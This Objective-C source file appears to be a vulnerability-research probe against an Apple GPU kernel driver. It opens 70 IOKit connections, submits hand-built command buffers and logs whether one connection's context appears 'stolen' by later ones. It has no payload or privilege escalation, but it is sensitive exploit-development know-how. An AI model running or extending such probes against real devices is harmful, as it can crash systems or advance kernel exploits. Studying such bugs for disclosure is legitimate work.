#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <mach/mach.h>

static int safe_write_mem(uint64_t dst, const void* src, size_t n) {
    // userland mapped pointer from sel 12 is directly writable
    memcpy((void*)dst, src, n);
    return 1;
}

static io_connect_t conns[80];
static uint64_t qids[80];

static uint64_t makeQ(io_connect_t c) {
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    uint64_t qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {qid, nqId};
    IOConnectCallMethod(c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    return qid;
}

static uint64_t submitSeg(io_connect_t c, uint64_t qid, const uint8_t* bytesA, uint32_t lenA, uint32_t segStart, uint32_t segEnd, int outerMode) {
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16]={0}, oB[16]={0}; size_t sA=16, sB=16;
    IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    uint64_t vaA = *(uint64_t*)oA, vaB = *(uint64_t*)oB;
    memset((void*)vaA, 0, 0x4000); memset((void*)vaB, 0, 0x400);
    memcpy((void*)vaA, bytesA, lenA);
    uint8_t* b = (uint8_t*)vaB;
    if (outerMode == 0) {
        // raw single type0 segment ctrl=0x80000000, w27=0
        *(uint32_t*)(b+8) = 1; *(uint32_t*)(b+12) = 0x80000000;
        *(uint32_t*)(b+0x18) = segStart; *(uint32_t*)(b+0x1c) = segEnd;
    } else {
        // outer type 0 with w27 = 0x30 (size of block: 0x10 + 0x20? or ctrl len)
        *(uint32_t*)(b+8) = 1; *(uint32_t*)(b+12) = 0x80000030;
        *(uint32_t*)(b+0x18) = segStart; *(uint32_t*)(b+0x1c) = segEnd;
    }
    uint8_t rec[0x40]={0}; *(uint32_t*)rec = *(uint32_t*)(oA+12); *(uint32_t*)(rec+4) = *(uint32_t*)(oB+12);
    uint64_t si[4]={qid,0,1,0x40}; uint64_t so[1]={0}; uint32_t soc=1;
    kern_return_t kr = IOConnectCallMethod(c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    usleep(80*1000);
    return ((uint64_t)kr << 32) | so[0];
}

int main() {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    FILE* lf = fopen([[docs stringByAppendingPathComponent:@"pool70.log"] UTF8String], "w");
    NSBundle* mb = [NSBundle mainBundle];
    NSData* dA = [NSData dataWithContentsOfFile:[mb pathForResource:@"compA" ofType:@"bin"]];
    const uint8_t* pA = (const uint8_t*)dA.bytes;
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));

    // Phase 1: Negative control - single connection submitted 70 times -> should always succeed (fast path after 1st)
    io_connect_t c0 = 0;
    IOServiceOpen(svc, mach_task_self(), 1, &c0);
    uint64_t q0 = makeQ(c0);
    int diffCnt0 = 0;
    for (int k = 0; k < 70; k++) {
        uint64_t r = submitSeg(c0, q0, pA, 0x404, 0xac, 0x404, 0);
        if (r != 0) { fprintf(lf, "ctrl same-conn k=%d r=%llx\n", k, (unsigned long long)r); diffCnt0++; }
    }
    fprintf(lf, "Control (same conn x70): non-zero results=%d\n", diffCnt0);
    fflush(lf);
    IOServiceClose(c0);
    usleep(200*1000);

    // Phase 2: 70 fresh connections, each submits once via mode 0 (type 0 w27=0)
    for (int i = 0; i < 70; i++) {
        io_connect_t c = 0;
        kern_return_t kopen = IOServiceOpen(svc, mach_task_self(), 1, &c);
        if (kopen != 0) { fprintf(lf, "open idx %d failed kr=%#x\n", i, kopen); fflush(lf); break; }
        conns[i] = c;
        qids[i] = makeQ(c);
        uint64_t r = submitSeg(c, qids[i], pA, 0x404, 0xac, 0x404, 0);
        fprintf(lf, "idx %2d: open=%#x submit kr=%#x status=%llu\n", i, kopen, (uint32_t)(r>>32), (unsigned long long)(uint32_t)r);
        fflush(lf);
    }
    // Phase 3: Re-submit on connection 0 and 1 (in case stolen -> m_contextID now -1 -> slow path again)
    for (int i = 0; i < 5; i++) {
        if (!conns[i]) continue;
        uint64_t r = submitSeg(conns[i], qids[i], pA, 0x404, 0xac, 0x404, 0);
        fprintf(lf, "re-submit idx %d: kr=%#x status=%llu\n", i, (uint32_t)(r>>32), (unsigned long long)(uint32_t)r);
        fflush(lf);
    }
    for (int i = 0; i < 70; i++) if (conns[i]) IOServiceClose(conns[i]);
    fprintf(lf, "all closed cleanly\n");
    fclose(lf);
    exit(0);
}
